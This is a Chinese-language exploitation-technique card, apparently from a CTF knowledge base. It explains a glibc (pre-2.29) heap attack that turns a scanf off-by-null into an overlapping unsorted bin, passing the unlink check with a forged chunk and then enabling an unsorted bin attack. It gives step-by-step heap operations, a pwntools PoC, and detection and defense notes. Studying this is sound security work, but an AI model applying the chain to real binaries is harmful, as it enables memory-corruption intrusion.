---
id: binary-pwn-heap-offby-null-shrink-unsorted-hole-fake-chunk-unlink-overlap-unsorted-attack
title: off-by-null（scanf 自动补 \0）把 0x110 unsorted bin 缩成 0x100 留 0x10 hole：在偏移 0xb0 伪造 free chunk 借 ghost 块 fd/bk 反指过 unlink check，free 后块向后合并出 0x1c0 重叠 unsorted bin，再借交叉区改 bk 进入 unsorted bin attack
type: scenario
domain: binary
path: binary/pwn/heap
technique: offby-null-shrink-unsorted-hole-fake-chunk-unlink-overlap
tags:
- pwn
- glibc
- heap
- off-by-null
- unsorted-bin
- unlink
- overlap
- unsorted-bin-attack
- scanf
- chunk-overlap
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1490
  verified_at: '2026-12-21T23:14:59+08:00'
  notes: 已对照原文全文与 gdb 截图核对：scanf 补 NUL 的 off-by-null 把 0x110 unsorted 块缩成 0x100 留 0x10 hole、0xb0 处伪造 free chunk 借 ghost 块反指过 unlink、合并出 0x1c0 重叠 unsorted bin 的步骤与原文一致（已按截图修正 size 字段表述并将 hole 值 0x3039 的来源标为推断）；与既有 off-by-null/unsorted bin 卡不同链。
url: /docs/binary/pwn/heap/binary-pwn-heap-offby-null-shrink-unsorted-hole-fake-chunk-unlink-overlap-unsorted-attack/
draft: false
kb_aliases:
- scanf 补 \0 的 off-by-null
- off-by-null 缩 unsorted bin 造 hole
- 0x10 hole 伪造 chunk
- 伪造 free chunk 过 unlink check
- ghost 块 fd/bk 反指过 unlink
- 重叠 unsorted bin 交叉区改 bk
- off-by-null 得到 unsorted bin attack 能力
---

## 一句话结论

全保护菜单堆题里 `new_heap` 用 `scanf("%168s")` 读 0xa8 字节时会多写 1 字节 `\0`，落在下一块 size 最低字节形成 off-by-null：把紧随其后的 0x110 unsorted bin chunk 的 size 清成 0x100，尾部留下 0x10 的 hole，而后块 `prev_size=0x110`、`PREV_INUSE=0`；再在偏移 0xb0 处伪造一个 fd/bk 指向「内容为 `p64(伪造块地址)*2` 的 ghost 块」的 free chunk 以通过 unlink 检查，free 后块触发向后合并，得到覆盖若干块的 0x1c0 重叠 unsorted bin，随后在交叉区分配小 unsorted bin 覆写其头部 bk，即具备 unsorted bin attack 能力。

## 原理

- **off-by-null 的来源**：`new_heap` 做 `malloc(0xa8)` 得到 0xb0 chunk（可用区 0xa8 含下一块的 `prev_size`），随后 `_isoc99_scanf("%168s", heap_table[i])` 最多读 0xa8 字节并在末尾补 `\0`，实际写 0xa9 字节；前 0xa8 字节填满下一块的 `prev_size` 区，第 0xa9 个字节正好是下一块 `size` 的最低字节，把它清零。
- **缩小 unsorted bin 造 hole**：先布局出「heap_0 后紧跟一个 0x110 的 unsorted bin chunk」的状态（原文流程：清理后 `new_heap("b")`×3，再 `remove_ghost/del_heap(0)/del_heap(2)/new_heap("s")×2/del_heap(0)/del_heap(1)` 造出 0x110 unsorted bin，然后 `new_heap("a"*0xa8)`）。`malloc` 后 heap_0 在开头分配，紧邻的 unsorted bin 位于偏移 0xb0 处、大小 0x110；off-by-null 把它的 size 从 0x110 打成 0x100，尾部多出 0x10 的 hole（原文 gdb：0x5555557571b0 起是 hole）。
- **为什么之后不合并/为什么能合并**：off-by-null 后 heap_2 的 `prev_size=0x110`、`PREV_INUSE=0`。再 `new_heap("s"); del_heap(0); del_heap(1)` 后两个 unsorted bin 没有合并，是因为 glibc 检查「hole 里第二个 8 字节」的值（原文正文写作 0x3091，截图 0x...1b0 处实为 0x3039；0x3039=12345，与流程中 `add_ghost(12345,...)` 传入的 id 吻合，原文作者称不知其来源，此归属为按数值推断），其最低位为 1 → 判定其前的块仍在使用中。反过来 `free(heap_2)` 时 glibc 按 heap_2 自己的 `prev_size=0x110` 回退到偏移 0xb0 处找前块，因 `PREV_INUSE=0` 认定前块已释放而触发向后合并。
- **伪造 free chunk 过 unlink check**：向后合并前要做 `unlink_chunk`：`P->fd->bk == P && P->bk->fd == P`。原文先 `add_ghost(12345, p64(heap + 0xb0)*2)` 让 ghost 块用户区前 16 字节（即其 fd/bk 字段）都写 P=heap+0xb0；再 `new_heap(p64(0)*8 + p64(0) + p64(0x111) + p64(heap) + p64(heap))` 在 P 处伪造：`prev_size=0`、`size=0x111`（&~7 为 0x110，既与 heap_2 的 prev_size 对上，又过 `chunksize(P) != prev_size(next_chunk(P))` 检查）、`fd=bk=heap`（ghost 块基址）。于是 FD->bk = *(ghost+0x18) = P、BK->fd = *(ghost+0x10) = P，检查通过。
- **得到 0x1c0 重叠 unsorted bin**：再 `new_heap("s")` 防止与 top chunk 合并，然后 `del_heap(2)`：0x110 前块 + 0xb0 heap_2 合并成 0x1c0 的 unsorted bin；它与之前留下的 0x50 smallbin、hole 等区域在物理上交叉重叠。
- **交叉区改 bk**：随后 `del_heap(0); new_heap("s")#0; new_heap("s")#2; del_heap(0); del_heap(2)` 在交叉区造出两个 unsorted bin（原文指出释放 heap_0 时某个被切割余下的小 smallbin `PREV_INUSE=1`，所以不与其上 unsorted bin 合并）。再次分配 heap 时会先把位于偏移 0x60、大小 0xb0 的 unsorted bin 拿给用户，其用户数据正好压在 0xb0 偏移、大小 0x1c0 的 unsorted bin 头部，从而可改写该 0x1c0 块的 `bk` 发起 unsorted bin attack。

## 触发条件

- glibc 2.29 之前（free 前向/后向合并与 unlink 检查行为如原文；2.29+ 的 unsorted bin 摘链新增 `bck->fd == victim` 校验会挡住后续 unsorted bin attack）。
- 程序存在「0xa8 可用即可读 0xa8 字节并补 NUL」这类 off-by-null 原语（如 `scanf("%168s")` 到 `malloc(0xa8)` 块）。
- 能把一个 unsorted bin chunk 摆到紧邻该 0xb0 块之后，且其后的块有 `prev_size`/`PREV_INUSE` 可被利用（原文为 0x110 的 unsorted bin + 0xb0 heap_2，`prev_size=0x110`、`PREV_INUSE=0`）。
- 有一个可控且有地址可算的块（如 ghost）能写入 `p64(P)*2` 以供 unlink 自洽，并且该块地址已知（需先泄 heap）。

## 利用步骤

1. 先完成 libc/heap 泄露，清理并初始化堆：`add_ghost(12345,"ssssssss")`，`new_heap("b")`×3，再经 `remove_ghost/del_heap(0)/del_heap(2)/new_heap("s")×2/del_heap(0)/del_heap(1)` 造出 0x110 unsorted bin。
2. `new_heap("a"*0xa8)` 触发 off-by-null：0x110 → 0x100，产生 0x10 hole；heap_2 保持 `prev_size=0x110`、`PREV_INUSE=0`。
3. `new_heap("s"); del_heap(0); del_heap(1)`（hole 内第二 qword 为奇数值 0x3039，两 unsorted bin 不合并）。
4. 伪造并过 unlink：
   - `add_ghost(12345, p64(heap + 0xb0)*2)` → ghost 块 fd/bk 字段都写 P；
   - `new_heap(p64(0)*8 + p64(0) + p64(0x111) + p64(heap) + p64(heap))` → P 处 fake chunk（size 0x111，fd=bk=ghost 基址）；
   - `new_heap("s")` 防止与 top 合并；`del_heap(2)` → 向后合并出 0x1c0 unsorted bin（重叠）。
5. 在交叉区再造两个 unsorted bin：`del_heap(0); new_heap("s"); new_heap("s"); del_heap(0); del_heap(2)`。
6. 下次分配 heap 时拿到偏移 0x60 的 0xb0 unsorted bin，覆写偏移 0xb0 的 0x1c0 unsorted bin 头部（`size`/`bk`）→ unsorted bin attack。

## PoC

```python
from pwn import *

# 前置：已泄 libc/heap；heap 变量为 ghost 块基址；堆布局见步骤 1
# 2) off-by-null：scanf("%168s") 追加的 \0 清掉下一块 size 低字节（0x110 -> 0x100）
new_heap(b"a" * 0xa8)

# 3) 留下 hole，两个 unsorted bin 不合并（hole 内第二 qword = 0x3039 为奇数）
new_heap(b"s"); del_heap(0); del_heap(1)

# 4) 伪造 P=heap+0xb0 处的 free chunk，用 ghost 块（内容 p64(P)*2）反指过 unlink check
add_ghost(12345, p64(heap + 0xb0) * 2)
new_heap(p64(0)*8 + p64(0) + p64(0x111) + p64(heap) + p64(heap))
new_heap(b"s")            # 防止和 top chunk 合并
del_heap(2)               # 向后合并 -> 0x1c0 重叠 unsorted bin

# 5) 交叉区再构造两个 unsorted bin，之后分配 0xb0 块即可覆盖 0x1c0 块的头部
del_heap(0)
new_heap(b"s")            # 0
new_heap(b"s")            # 2
del_heap(0)
del_heap(2)
```

- 原文对应 gdb 事实：0x...0b0 处 unsorted chunk 由 0x110 变为 0x100（size 字段=0x100，低字节连同 PREV_INUSE 位一起被清零）、0x...1b0 处 `0x3039`、0x...1c0 处 `prev_size=0x110, size=0xb0`。
- 文中说明：改完 0x1c0 块的首部后即可进行 unsorted bin attack（把 `bk` 指向目标-0x10，size 配成与本次请求匹配的 0xb1，见关联卡）。

## 变体与关联

- 关联：[[binary-pwn-heap-offby-null-shrink-split-merge-stale-prev-size]]（不可控 prev_size 的 off-by-null 缩大块再靠残留 prev_size 合并）、[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]（off-by-null + prev_size 的 unlink 重叠）、[[binary-pwn-heap-glibc231-offby-null-no-uaf-overlap-tcache-freehook]]。
- 关联：[[binary-pwn-heap-unsorted-bin-attack-arbitrary-address-write]]（unsorted bin attack 基础）。
- 关联：[[binary-pwn-heap-unsorted-bin-attack-stdin-io-buf-end-shortbuf-malloc-hook-printerr]]（本篇用该 unsorted bin attack 能力打的最终目标）。
- 变体：若不是 scanf 而是 read/strcpy 等写满后补 NUL；hole 的大小 = 原 size 与缩小后 size 之差，可调为更大；伪造块也可借 house-of-* 系列其它技巧代替。

## 检测与防御

- 防御：输入函数不要越界补 NUL（用 `%168s` 这类按宽度读时确认目标块有 1 字节余量）；对 chunk size 的低字节被清零做一致性检查（glibc 2.29+ 对 unsorted bin 摘链加 `bck->fd == victim` 校验，且 2.29 后 `prev_size` 与 `size` 一致性检查更严）。
- 防御：检查 `inuse_bit_at_offset`/`prev_inuse` 与 `prev_size` 的逻辑一致性；开启 Full RELRO/PIE/Canary 仅增加门槛，不拦此手法。
- 检测：heap 中出现 size 低字节为 0 的异常、相邻 chunk 的 `prev_size` 与 `size` 不一致、unlink 阶段报 `corrupted size vs. prev_size` / `corrupted double-linked list`。
